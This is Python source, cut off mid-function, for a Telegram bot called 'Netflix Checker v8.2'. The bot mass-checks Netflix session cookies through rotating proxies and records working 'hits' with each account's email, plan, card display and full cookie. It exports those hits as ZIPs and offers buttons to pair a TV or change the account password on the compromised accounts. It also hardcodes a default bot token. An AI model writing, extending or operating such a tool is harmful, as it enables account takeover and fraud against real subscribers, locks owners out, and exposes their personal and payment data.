l"""bot.py — Telegram UI for Netflix Checker v8.2."""

import asyncio
import contextlib
import html
import io
import logging
import os
import re
import sqlite3
import threading
import time
import zipfile
from concurrent.futures import ThreadPoolExecutor
from dataclasses import dataclass, field
from datetime import datetime
from pathlib import Path

from telegram import (
    InlineKeyboardButton,
    InlineKeyboardMarkup,
    ReplyKeyboardMarkup,
    Update,
)
from telegram.constants import ParseMode
from telegram.error import BadRequest, RetryAfter, TelegramError
from telegram.ext import (
    ApplicationBuilder,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

from checker import (
    CheckResult,
    ProxyPool,
    auto_parse_cookies,
    build_hits_zip,
    change_password,
    check_proxy,
    check_with_retry,
    format_clean_cookie,
    format_netscape_cookie,
    init_db,
    parse_proxy,
    save_hit_db,
    split_cookies_from_text,
    tv_activate,
)

# ============================================================
# ==================== CONFIG ================================
# ============================================================

TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "8715756346:AAHXSSsgz2MYp8PhaZY88NUpbwfqgRxvLDA").strip()

# Empty string / unset = ALL USERS ALLOWED
# Set e.g. "123456789" to restrict to specific user IDs
ALLOWED_USER_IDS = {
    int(x)
    for x in os.environ.get("ALLOWED_USER_IDS", "").replace(" ", "").split(",")
    if x.strip().isdigit()
}

DATA_DIR = Path(os.environ.get("DATA_DIR", "./data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
DB_PATH = str(DATA_DIR / "hits.db")

MAX_THREADS = int(os.environ.get("MAX_THREADS", "100"))
DEFAULT_THREADS = int(os.environ.get("DEFAULT_THREADS", "20"))
DEFAULT_RETRIES = int(os.environ.get("DEFAULT_RETRIES", "3"))
MAX_COOKIES_PER_JOB = int(os.environ.get("MAX_COOKIES_PER_JOB", "50000"))

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    level=os.environ.get("LOG_LEVEL", "INFO"),
)
log = logging.getLogger("nftg")

# ============================================================
# ==================== MENU ==================================
# ============================================================

MENU_CHECK = "🍿 Check Cookies"
MENU_PROXIES = "🌐 Proxies"
MENU_SETTINGS = "⚙️ Settings"
MENU_STATUS = "📊 Status"
MENU_HITS = "🏆 Hits"
MENU_EXPORT = "📥 Export"
MENU_TV = "📺 TV Activate"
MENU_PASSWORD = "🔐 Password"
MENU_HELP = "❓ Help"

MENU_BUTTONS = {
    MENU_CHECK,
    MENU_PROXIES,
    MENU_SETTINGS,
    MENU_STATUS,
    MENU_HITS,
    MENU_EXPORT,
    MENU_TV,
    MENU_PASSWORD,
    MENU_HELP,
}

REPLY_KEYBOARD = ReplyKeyboardMarkup(
    [
        [MENU_CHECK, MENU_PROXIES],
        [MENU_SETTINGS, MENU_STATUS],
        [MENU_HITS, MENU_EXPORT],
        [MENU_TV, MENU_PASSWORD],
        [MENU_HELP],
    ],
    resize_keyboard=True,
    input_field_placeholder="Paste cookies or send .txt file…",
)

# ============================================================
# ==================== STATE =================================
# ============================================================

class State:
    def __init__(self):
        self.flows = {}
        self.jobs = {}
        self.proxy_pool = ProxyPool()
        self.hits = {}
        self.hit_counter = 0
        self.hit_order = []
        self.default_threads = DEFAULT_THREADS
        self.default_retries = DEFAULT_RETRIES

    def add_hit(self, result: CheckResult) -> int:
        self.hit_counter += 1
        hid = self.hit_counter
        self.hits[hid] = result
        self.hit_order.append(hid)
        if len(self.hit_order) > 1000:
            old = self.hit_order[:500]
            self.hit_order = self.hit_order[500:]
            for k in old:
                self.hits.pop(k, None)
        return hid

    def get_hit(self, hid: int):
        return self.hits.get(hid)

    def recent_hits_with_ids(self, n: int = 30):
        out = []
        for h in reversed(self.hit_order[-n:]):
            if h in self.hits:
                out.append((h, self.hits[h]))
        return out

    def recent_hits(self, n: int = 30):
        return [hit for _, hit in self.recent_hits_with_ids(n)]


ST = State()


@dataclass
class CheckJob:
    chat_id: int
    cookies: list
    threads: int
    retries: int
    proxy_pool: ProxyPool
    stop: threading.Event = field(default_factory=threading.Event)
    done: bool = False
    total: int = 0
    checked: int = 0
    hits: int = 0
    ultra: int = 0
    premium: int = 0
    standard: int = 0
    basic: int = 0
    other: int = 0
    error: int = 0
    bad: int = 0
    blocked: int = 0
    started: float = 0.0
    message_id: int = None

    def __post_init__(self):
        self.total = len(self.cookies)

# ============================================================
# ==================== AUTH ==================================
# ============================================================

def restricted(func):
    async def wrapper(update: Update, ctx: ContextTypes.DEFAULT_TYPE):
        u = update.effective_user
        c = update.effective_chat
        m = update.effective_message
        if not u or not c:
            return
        if c.type != "private":
            if m:
                await m.reply_text("💬 This bot works in private chat only.")
            return
        if ALLOWED_USER_IDS and u.id not in ALLOWED_USER_IDS:
            if m:
                await m.reply_text(
                    f"🚫 <b>Access denied.</b>\n\nYour ID: <code>{u.id}</code>",
                    parse_mode=ParseMode.HTML,
                )
            return
        return await func(update, ctx)

    wrapper.__name__ = func.__name__
    return wrapper

# ============================================================
# ==================== FORMATTING ============================
# ============================================================

def esc(v) -> str:
    return html.escape(str(v), quote=False)


def fmt_eta(s: float) -> str:
    s = max(0, int(s))
    if s < 60:
        return f"{s}s"
    if s < 3600:
        return f"{s // 60}m {s % 60:02d}s"
    return f"{s // 3600}h {(s % 3600) // 60}m"


def bar(pct: float, width: int = 14) -> str:
    filled = max(0, min(width, int(round(width * pct / 100))))
    return "█" * filled + "░" * (width - filled)


def progress_text(job: CheckJob) -> str:
    elapsed = max(time.monotonic() - job.started, 0.001)
    rate = job.checked / elapsed
    remaining = (job.total - job.checked) / rate if rate > 0 else 0
    pct = (job.checked / job.total * 100) if job.total else 0

    lines = [
        "⏳ <b>Checking cookies…</b>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"<code>{bar(pct)}</code>  <b>{pct:.0f}%</b>",
        "",
        f"📊 <b>{job.checked}</b> / {job.total}",
        f"💎 Hits: <b>{job.hits}</b>  "
        f"<i>(👑{job.ultra} ⭐{job.premium} ✳️{job.standard} ✴️{job.basic})</i>",
        f"❌ Bad: {job.bad}  ·  ⚠️ Err: {job.error}  ·  🚫 Blocked: {job.blocked}",
        f"👥 {job.threads}w  ·  ⚡ {rate:.1f}/s  ·  ⏱ ETA {fmt_eta(remaining)}",
    ]
    if job.proxy_pool.has:
        alive = len(job.proxy_pool)
        lines.append(
            f"🌐 Proxies: <b>{alive}</b>/{job.proxy_pool.initial_total} alive  ·  "
            f"{job.proxy_pool.killed_count} killed"
        )
    return "\n".join(lines)


def hit_keyboard(hid: int) -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [
            [
                InlineKeyboardButton(
                    "📋 NetflixId", callback_data=f"h:nfid:{hid}"
                ),
                InlineKeyboardButton(
                    "🍪 Cookie", callback_data=f"h:cookie:{hid}"
                ),
            ],
            [
                InlineKeyboardButton(
                    "🔗 Open", callback_data=f"h:open:{hid}"
                ),
                InlineKeyboardButton(
                    "📺 TV", callback_data=f"h:tv:{hid}"
                ),
                InlineKeyboardButton(
                    "🔐 PW", callback_data=f"h:pw:{hid}"
                ),
            ],
        ]
    )


def format_hit(r: CheckResult) -> str:
    icon = {"HIT": "🟢", "ON_HOLD": "🟡", "FREE": "🔵"}.get(
        r.status, "⚪️"
    )
    tier_badge = {
        "ULTRA_PREMIUM": "👑 ULTRA PREMIUM",
        "PREMIUM": "⭐ PREMIUM",
        "STANDARD": "✳️ STANDARD",
        "BASIC": "✴️ BASIC",
    }.get(r.tier, f"🔸 {r.tier}")

    cd = (
        f"{r.country_code} · {r.country_name}"
        if r.country_name and r.country_name != r.country_code
        else r.country_code
    )

    lines = [
        f"{icon} <b>{esc(r.status)}</b>",
        f"{tier_badge}",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        f"📧 <code>{esc(r.email)}</code>",
        f"🌍 {esc(cd)}",
    ]
    if r.plan and r.plan not in ("UNKNOWN", "N/A"):
        lines.append(f"🎬 <b>{esc(r.plan)}</b>")
    if r.price not in ("Unknown", "N/A", ""):
        nxt = (
            f"  ·  next {esc(r.next_billing)}"
            if r.next_billing not in ("Unknown", "N/A", "")
            else ""
        )
        lines.append(f"💳 <b>{esc(r.price)}</b>{nxt}")
    if r.video_quality not in ("N/A", ""):
        lines.append(
            f"📺 {esc(r.video_quality)} × {esc(r.screens)} screens"
        )
    if r.profiles:
        lines.append(f"👥 {r.profiles} profiles")
        if r.profile_names and r.profile_names != "N/A":
            names = r.profile_names
            if len(names) > 70:
                names = names[:70] + "…"
            lines.append(f"    <i>{esc(names)}</i>")
    if r.extra_members:
        lines.append(f"➕ {r.extra_members} extra member(s)")
    if r.card_display not in ("N/A", ""):
        lines.append(f"🏦 {esc(r.card_display)}")
    if r.member_since not in ("Unknown", "N/A", ""):
        lines.append(f"🗓 Member since {esc(r.member_since)}")
    if r.login_url and r.login_url != "N/A":
        lines.append(
            f'🔗 <a href="{html.escape(r.login_url)}">Open Account</a>'
        )
    if r.cookie:
        c = r.cookie[:800]
        lines.append(
            f"🍪 <code>{esc(c)}{'…' if len(r.cookie) > 800 else ''}</code>"
        )
    return "\n".join(lines)


async def extract_text(msg) -> str:
    if not msg:
        return ""
    if msg.document:
        doc = msg.document
        name = (doc.file_name or "").lower()
        mime = doc.mime_type or ""
        if not (
            name.endswith((".txt", ".json", ".zip"))
            or mime.startswith("text/")
        ):
            return ""
        if doc.file_size and doc.file_size > 50 * 1024 * 1024:
            return ""
        data = await (await doc.get_file()).download_as_bytearray()
        if name.endswith(".zip"):
            cookies = []
            try:
                with zipfile.ZipFile(io.BytesIO(bytes(data)), "r") as z:
                    for nm in z.namelist():
                        if nm.endswith((".txt", ".json")):
                            cookies.extend(
                                split_cookies_from_text(
                                    z.read(nm).decode("utf-8", "ignore")
                                )
                            )
            except Exception:
                pass
            return "\n\n".join(cookies)
        return bytes(data).decode("utf-8", "ignore")
    return msg.text or msg.caption or ""


def dedupe(items):
    seen, out = set(), []
    for x in items:
        x = x.strip()
        if x and x not in seen:
            seen.add(x)
            out.append(x)
    return out


def parse_cookie_input(text: str) -> list:
    return split_cookies_from_text(text)

# ============================================================
# ==================== JOB RUNNER ============================
# ============================================================

async def _hit_sender(bot, chat_id: int, queue: asyncio.Queue):
    while True:
        item = await queue.get()
        if item is None:
            break
        result, hid = item
        try:
            await bot.send_message(
                chat_id,
                format_hit(result),
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
                reply_markup=hit_keyboard(hid),
            )
        except RetryAfter as e:
            await asyncio.sleep(float(e.retry_after) + 1)
            with contextlib.suppress(TelegramError):
                await bot.send_message(
                    chat_id,
                    format_hit(result),
                    parse_mode=ParseMode.HTML,
                    reply_markup=hit_keyboard(hid),
                )
        except TelegramError as e:
            log.warning("send failed: %s", e)
        await asyncio.sleep(0.9)


async def _progress_reporter(bot, chat_id: int, job: CheckJob):
    while not job.done:
        await asyncio.sleep(2.5)
        if not job.message_id:
            continue
        try:
            await bot.edit_message_text(
                progress_text(job),
                chat_id=chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        except RetryAfter:
            pass
        except (BadRequest, TelegramError):
            pass


async def _run_job(bot, job: CheckJob):
    job.started = time.monotonic()
    queue = asyncio.Queue()
    sender = asyncio.create_task(_hit_sender(bot, job.chat_id, queue))
    reporter = asyncio.create_task(
        _progress_reporter(bot, job.chat_id, job)
    )

    ck_queue = asyncio.Queue()
    for c in job.cookies:
        ck_queue.put_nowait(c)

    async def worker():
        while True:
            try:
                cookie = ck_queue.get_nowait()
            except asyncio.QueueEmpty:
                return
            if job.stop.is_set():
                return
            try:
                result = await asyncio.to_thread(
                    check_with_retry,
                    cookie,
                    job.proxy_pool,
                    job.retries,
                    job.stop,
                )
            except Exception as e:
                result = CheckResult(
                    status="ERROR",
                    msg=str(e),
                    cookie=format_clean_cookie(cookie),
                )
            job.checked += 1
            st = result.status
            if st in ("HIT", "ON_HOLD", "FREE"):
                job.hits += 1
                if result.tier == "ULTRA_PREMIUM":
                    job.ultra += 1
                elif result.tier == "PREMIUM":
                    job.premium += 1
                elif result.tier == "STANDARD":
                    job.standard += 1
                elif result.tier == "BASIC":
                    job.basic += 1
                else:
                    job.other += 1
                hid = ST.add_hit(result)
                save_hit_db(result, DB_PATH)
                queue.put_nowait((result, hid))
            elif st == "BLOCKED":
                job.blocked += 1
            elif st == "ERROR":
                job.error += 1
            else:
                job.bad += 1

    workers = [asyncio.create_task(worker()) for _ in range(job.threads)]
    try:
        await asyncio.gather(*workers, return_exceptions=True)
    finally:
        queue.put_nowait(None)
        job.done = True
        await asyncio.gather(sender, return_exceptions=True)
        reporter.cancel()
        with contextlib.suppress(Exception):
            await reporter

    elapsed = time.monotonic() - job.started
    stopped = "\n🛑 <i>Stopped early</i>" if job.stop.is_set() else ""
    summary = (
        f"🏁 <b>Check Complete</b>{stopped}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"⏱ Elapsed: <b>{fmt_eta(elapsed)}</b>\n"
        f"📊 Checked: <b>{job.checked}</b>/{job.total}\n\n"
        f"💎 Hits: <b>{job.hits}</b>\n"
        f"  👑 Ultra Premium: {job.ultra}\n"
        f"  ⭐ Premium: {job.premium}\n"
        f"  ✳️ Standard: {job.standard}\n"
        f"  ✴️ Basic: {job.basic}\n"
        f"  🔸 Other: {job.other}\n\n"
        f"❌ Bad: {job.bad}  ·  ⚠️ Err: {job.error}  ·  🚫 Blocked: {job.blocked}\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "Use /export to download, /tv for TV, /password for password."
    )
    try:
        if job.message_id:
            await bot.edit_message_text(
                summary,
                chat_id=job.chat_id,
                message_id=job.message_id,
                parse_mode=ParseMode.HTML,
                disable_web_page_preview=True,
            )
        else:
            await bot.send_message(
                job.chat_id, summary, parse_mode=ParseMode.HTML
            )
    except TelegramError as e:
        log.warning("summary failed: %s", e)


async def launch_job(update, ctx, cookies):
    chat_id = update.effective_chat.id
    msg = update.effective_message
    existing = ST.jobs.get(chat_id)
    if existing and not existing.done:
        await msg.reply_text(
            "⚠️ A job is already running here.\n"
            "Use /stop to cancel it first, or /status to view progress."
        )
        return
    cookies = dedupe(cookies)[:MAX_COOKIES_PER_JOB]
    if not cookies:
        await msg.reply_text("❌ No usable cookies found.")
        return

    job = CheckJob(
        chat_id=chat_id,
        cookies=cookies,
        threads=min(ST.default_threads, MAX_THREADS),
        retries=ST.default_retries,
        proxy_pool=ST.proxy_pool,
    )
    ST.jobs[chat_id] = job

    status = await msg.reply_text(
        "🚀 <b>Job started</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"🍪 Cookies: <b>{job.total}</b>\n"
        f"👥 Workers: <b>{job.threads}</b>\n"
        f"🔄 Retries: <b>{job.retries}</b>\n"
        f"🌐 Proxies: <b>{len(job.proxy_pool) or 'direct'}</b>",
        parse_mode=ParseMode.HTML,
    )
    job.message_id = status.message_id
    asyncio.create_task(_run_job(ctx.bot, job))

# ============================================================
# ==================== COMMANDS ==============================
# ============================================================

def main_menu_text() -> str:
    return (
        "🍿 <b>Netflix Checker v8.2</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
        "📁 <b>Send a .txt / .json / .zip file</b> with cookies\n"
        "📋 <b>Paste cookies</b> directly\n"
        "💬 Or reply to a message with /check\n\n"
        "<b>Supported formats</b>\n"
        "• Single cookie\n"
        "• One-per-line .txt\n"
        "• Combo email:pass|cookie\n"
        "• Netscape cookie file\n"
        "• JSON array (multi-account)\n"
        "• ZIP of .txt / .json\n\n"
        f"⚙️ Workers: <b>{ST.default_threads}</b>  ·  "
        f"Retries: <b>{ST.default_retries}</b>  ·  "
        f"Proxies: <b>{len(ST.proxy_pool) or 'direct'}</b>\n\n"
        "👇 <i>Use the menu below</i>"
    )


async def cmd_start(update, ctx):
    await update.effective_message.reply_text(
        main_menu_text(),
        parse_mode=ParseMode.HTML,
        reply_markup=REPLY_KEYBOARD,
        disable_web_page_preview=True,
    )


async def cmd_help(update, ctx):
    await cmd_start(update, ctx)


async def cmd_id(update, ctx):
    u = update.effective_user
    mode = (
        "🔓 Open to all users"
        if not ALLOWED_USER_IDS
        else "🔒 Restricted"
    )
    await update.effective_message.reply_text(
        f"👤 <b>Your Info</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        f"User ID: <code>{u.id}</code>\n"
        f"Chat ID: <code>{update.effective_chat.id}</code>\n"
        f"Name: {esc(u.first_name)} {esc(u.last_name or '')}\n"
        f"Username: @{esc(u.username) if u.username else '—'}\n\n"
        f"Bot mode: <b>{mode}</b>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_check(update, ctx):
    msg = update.effective_message
    text = ""
    if msg.reply_to_message:
        text = await extract_text(msg.reply_to_message)
    if not text and ctx.args:
        text = " ".join(ctx.args)
    if not text.strip():
        await msg.reply_text(
            "💡 <b>How to start a check</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n\n"
            "• Send a <code>.txt</code> / <code>.json</code> / <code>.zip</code> file\n"
            "• Paste a cookie into the chat\n"
            "• Reply to a cookie with <code>/check</code>\n"
            "• Or <code>/check &lt;cookie&gt;</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    cookies = parse_cookie_input(text)
    await launch_job(update, ctx, cookies)


@restricted
async def cmd_status(update, ctx):
    job = ST.jobs.get(update.effective_chat.id)
    if not job:
        await update.effective_message.reply_text(
            "📊 No job running in this chat."
        )
        return
    await update.effective_message.reply_text(
        progress_text(job),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_stop(update, ctx):
    job = ST.jobs.get(update.effective_chat.id)
    if not job or job.done:
        await update.effective_message.reply_text("Nothing running.")
        return
    job.stop.set()
    await update.effective_message.reply_text(
        "🛑 <b>Stopping…</b>\n<i>In-flight checks will finish first.</i>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_cancel(update, ctx):
    uid = update.effective_user.id
    if uid in ST.flows:
        ST.flows.pop(uid, None)
        await update.effective_message.reply_text("✅ Flow cancelled.")
    else:
        await update.effective_message.reply_text("Nothing to cancel.")


@restricted
async def cmd_threads(update, ctx):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"👥 <b>Workers</b>: {ST.default_threads} / max {MAX_THREADS}\n"
            f"Usage: <code>/threads 30</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_threads = max(1, min(int(ctx.args[0]), MAX_THREADS))
    await update.effective_message.reply_text(
        f"✅ Workers set to <b>{ST.default_threads}</b>",
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_retries(update, ctx):
    if not ctx.args or not ctx.args[0].isdigit():
        await update.effective_message.reply_text(
            f"🔄 <b>Retries</b>: {ST.default_retries}\n"
            f"Usage: <code>/retries 5</code>",
            parse_mode=ParseMode.HTML,
        )
        return
    ST.default_retries = max(1, min(int(ctx.args[0]), 10))
    await update.effective_message.reply_text(
        f"✅ Retries set to <b>{ST.default_retries}</b>",
        parse_mode=ParseMode.HTML,
    )

# ============================================================
# ==================== PROXIES ===============================
# ============================================================

async def _test_proxies_parallel(proxies):
    with ThreadPoolExecutor(
        max_workers=min(60, max(4, len(proxies)))
    ) as ex:
        results = list(ex.map(check_proxy, proxies))
    return [
        (p, lat)
        for p, (ok, _, lat) in zip(proxies, results)
        if ok
    ]


@restricted
async def cmd_proxies(update, ctx):
    msg = update.effective_message
    args = ctx.args or []

    if not args:
        alive = ST.proxy_pool.get_alive_proxies()
        if not alive:
            await msg.reply_text(
                "🌐 <b>Proxies</b>\n"
                "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
                "⚠️ <b>No proxies configured</b>\n"
                "All checks will go direct.\n\n"
                "<b>Commands</b>\n"
                "<code>/proxies add &lt;list&gt;</code> — or reply to file\n"
                "<code>/proxies test</code> — retest alive\n"
                "<code>/proxies clear</code> — remove all",
                parse_mode=ParseMode.HTML,
            )
            return
        shown = "\n".join(f"• <code>{esc(p)}</code>" for p in alive[:20])
        await msg.reply_text(
            f"🌐 <b>{len(alive)}</b> / {ST.proxy_pool.initial_total} alive\n"
            f"🚫 {ST.proxy_pool.killed_count} killed\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{shown}",
            parse_mode=ParseMode.HTML,
        )
        return

    sub = args[0].lower()

    if sub == "clear":
        ST.proxy_pool = ProxyPool()
        await msg.reply_text("🧹 Proxies cleared.")
        return

    if sub == "test":
        alive = ST.proxy_pool.get_alive_proxies()
        if not alive:
            await msg.reply_text("No proxies to test.")
            return
        await msg.reply_text(f"⏳ Testing {len(alive)} proxies…")
        working = await _test_proxies_parallel(alive)
        ST.proxy_pool.set_working(working)
        await msg.reply_text(
            f"✅ <b>{len(working)}</b>/{len(alive)} alive.",
            parse_mode=ParseMode.HTML,
        )
        return

    if sub == "add":
        raw = " ".join(args[1:]) if len(args) > 1 else ""
        if not raw and msg.reply_to_message:
            raw = await extract_text(msg.reply_to_message) or ""
        proxies = [
            p.strip()
            for line in (raw or "").splitlines()
            for p in line.split(",")
            if p.strip()
        ]
        proxies = [p for p in proxies if parse_proxy(p)]
        if not proxies:
            await msg.reply_text("❌ No valid proxies found.")
            return
        await msg.reply_text(f"⏳ Testing {len(proxies)} proxies…")
        working = await _test_proxies_parallel(proxies)
        ST.proxy_pool.set_working(working)
        await msg.reply_text(
            f"✅ <b>{len(working)}</b>/{len(proxies)} alive\n"
            f"🚫 Failed: {len(proxies) - len(working)}",
            parse_mode=ParseMode.HTML,
        )
        return

    proxies = [
        p.strip()
        for line in " ".join(args).splitlines()
        for p in line.split(",")
        if p.strip()
    ]
    proxies = [p for p in proxies if parse_proxy(p)]
    if not proxies:
        await msg.reply_text(
            "Unknown subcommand. Try /proxies add|test|clear"
        )
        return
    await msg.reply_text(f"⏳ Testing {len(proxies)} proxies…")
    working = await _test_proxies_parallel(proxies)
    ST.proxy_pool.set_working(working)
    await msg.reply_text(
        f"✅ {len(working)}/{len(proxies)} alive."
    )

# ============================================================
# ==================== HITS ==================================
# ============================================================

@restricted
async def cmd_hits(update, ctx):
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, timestamp "
            "FROM hits ORDER BY timestamp DESC LIMIT 25"
        ).fetchall()
        total = conn.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text(
            "🏆 <b>No hits stored yet.</b>\n"
            "Run a check first with /check or send a file.",
            parse_mode=ParseMode.HTML,
        )
        return
    lines = [
        f"🏆 <b>Hits</b>  <i>({total} total)</i>",
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━",
        "",
    ]
    for email, tier, cc, plan, price, ts in rows:
        icon = {
            "ULTRA_PREMIUM": "👑",
            "PREMIUM": "⭐",
            "STANDARD": "✳️",
            "BASIC": "✴️",
        }.get(tier, "🔸")
        lines.append(f"{icon} <code>{esc(email)}</code>")
        lines.append(f"    {esc(plan)} · {esc(cc)}")
    lines.append("")
    lines.append("📥 Use <code>/export</code> to download all as ZIP.")
    await update.effective_message.reply_text(
        "\n".join(lines),
        parse_mode=ParseMode.HTML,
        disable_web_page_preview=True,
    )


@restricted
async def cmd_export(update, ctx):
    try:
        conn = sqlite3.connect(DB_PATH)
        rows = conn.execute(
            "SELECT email, tier, country, plan, price, login_url, cookie "
            "FROM hits ORDER BY timestamp DESC"
        ).fetchall()
        conn.close()
    except Exception as e:
        await update.effective_message.reply_text(f"DB error: {e}")
        return
    if not rows:
        await update.effective_message.reply_text("📭 No hits to export.")
        return

    results = []
    for email, tier, cc, plan, price, url, cookie in rows:
        results.append(
            CheckResult(
                status="HIT",
                email=email,
                tier=tier,
                country_code=cc,
                plan=plan,
                price=price,
                login_url=url,
                cookie=cookie,
            )
        )

    buf = build_hits_zip(results)
    await update.effective_message.reply_document(
        document=buf,
        filename=f"netflix_hits_{datetime.now():%Y%m%d_%H%M%S}.zip",
        caption=(
            f"📦 <b>{len(results)}</b> hits grouped by tier/country\n"
            f"🕒 {datetime.now():%Y-%m-%d %H:%M}"
        ),
        parse_mode=ParseMode.HTML,
    )


@restricted
async def cmd_clearhits(update, ctx):
    conn = sqlite3.connect(DB_PATH)
    conn.execute("DELETE FROM hits")
    conn.commit()
    conn.close()
    ST.hits.clear()
    ST.hit_order.clear()
    await update.effective_message.reply_text(
        "🧹 <b>All hits cleared.</b>", parse_mode=ParseMode.HTML
    )

# ============================================================
# ==================== HIT CARD ACTIONS ======================
# ============================================================

async def on_hit_action(update, ctx):
    q = update.callback_query
    parts = q.data.split(":")
    if len(parts) != 3:
        await q.answer("Invalid", show_alert=False)
        return
    _, action, hid_str = parts
    try:
        hid = int(hid_str)
    except ValueError:
        await q.answer("Invalid")
        return
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired (too old)", show_alert=True)
        return

    uid = q.from_user.id

    if action == "nfid":
        await q.answer("Sending NetflixId…")
        parsed = auto_parse_cookies(hit.cookie)
        nfid = parsed.get("NetflixId", hit.cookie)
        await q.message.reply_text(
            f"🔑 <b>NetflixId</b>\n<code>{esc(nfid)}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "cookie":
        await q.answer("Sending cookie…")
        await q.message.reply_text(
            f"🍪 <b>Full Cookie</b>\n<code>{esc(hit.cookie)}</code>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "open":
        url = (
            hit.login_url
            if hit.login_url and hit.login_url != "N/A"
            else "https://www.netflix.com/login"
        )
        await q.answer()
        await q.message.reply_text(
            f"🔗 {url}", disable_web_page_preview=True
        )
        return

    if action == "tv":
        ST.flows[uid] = {
            "type": "tv",
            "step": "await_code",
            "hits": [hit],
        }
        await q.answer("TV flow started")
        await q.message.reply_text(
            f"📺 <b>TV Activation</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the numeric TV code (e.g. <code>12345678</code>).\n"
            "<i>Send /cancel to abort.</i>",
            parse_mode=ParseMode.HTML,
        )
        return

    if action == "pw":
        ST.flows[uid] = {
            "type": "pw",
            "step": "await_old",
            "hit": hit,
            "old": None,
            "new": None,
        }
        await q.answer("Password flow started")
        await q.message.reply_text(
            f"🔐 <b>Password Change</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"Account: <code>{esc(hit.email)}</code>\n\n"
            "Send the <b>current password</b>.\n"
            "<i>Your message will be auto-deleted after reading.</i>\n\n"
            "Send /cancel to abort.",
            parse_mode=ParseMode.HTML,
        )
        return

    await q.answer()

# ============================================================
# ==================== TV FLOW ===============================
# ============================================================

@restricted
async def cmd_tv(update, ctx):
    items = ST.recent_hits_with_ids(30)
    if not items:
        await update.effective_message.reply_text(
            "📺 No hits yet. Run a check first."
        )
        return
    buttons = [
        [
            InlineKeyboardButton(
                f"{h.email} — {h.plan}",
                callback_data=f"tvpick:{hid}",
            )
        ]
        for hid, h in items
    ]
    await update.effective_message.reply_text(
        "📺 <b>TV Activation</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "Pick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_tv_pick(update, ctx):
    q = update.callback_query
    uid = q.from_user.id
    hid = int(q.data.split(":")[1])
    hit = ST.get_hit(hid)
    if not hit:
        await q.answer("Hit expired", show_alert=True)
        return
    ST.flows[uid] = {
        "type": "tv",
        "step": "await_code",
        "hits": [hit],
    }
    await q.edit_message_text(
        f"📺 Send numeric TV code for <code>{esc(hit.email)}</code>.\n\n"
        "Send /cancel to abort.",
        parse_mode=ParseMode.HTML,
    )


async def _heartbeat(msg, text: str):
    while True:
        await asyncio.sleep(6)
        try:
            await msg.edit_text(text, parse_mode=ParseMode.HTML)
        except TelegramError:
            pass


async def _run_tv(update, ctx, hits, code: str):
    msg = await update.effective_message.reply_text(
        f"⏳ <b>Activating</b> <code>{code}</code>\n"
        f"<i>Testing {len(hits)} cookie(s)…</i>",
        parse_mode=ParseMode.HTML,
    )
    hb = asyncio.create_task(
        _heartbeat(msg, f"⏳ Still trying {len(hits)} cookie(s)…")
    )
    try:
        success, message, email = await asyncio.to_thread(
            tv_activate,
            [(h.email, h.cookie) for h in hits],
            code,
            ST.proxy_pool,
            None,
            None,
        )
    finally:
        hb.cancel()
        with contextlib.suppress(Exception):
            await hb

    if success:
        await msg.edit_text(
            f"✅ <b>Success!</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{esc(message)}",
            parse_mode=ParseMode.HTML,
        )
    else:
        await msg.edit_text(
            f"❌ <b>Failed</b>\n"
            "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
            f"{esc(message)}",
            parse_mode=ParseMode.HTML,
        )

# ============================================================
# ==================== PASSWORD FLOW =========================
# ============================================================

@restricted
async def cmd_password(update, ctx):
    items = ST.recent_hits_with_ids(30)
    if not items:
        await update.effective_message.reply_text(
            "🔐 No hits yet. Run a check first."
        )
        return
    buttons = [
        [
            InlineKeyboardButton(
                f"{h.email} — {h.plan}",
                callback_data=f"pwpick:{hid}",
            )
        ]
        for hid, h in items
    ]
    await update.effective_message.reply_text(
        "🔐 <b>Password Change</b>\n"
        "━━━━━━━━━━━━━━━━━━━━━━━━━━━\n"
        "Pick a cookie:",
        parse_mode=ParseMode.HTML,
        reply_markup=InlineKeyboardMarkup(buttons),
    )


async def on_pw_pick(update, ctx):
    q = update.callback_query
    uid = q.from_user.id
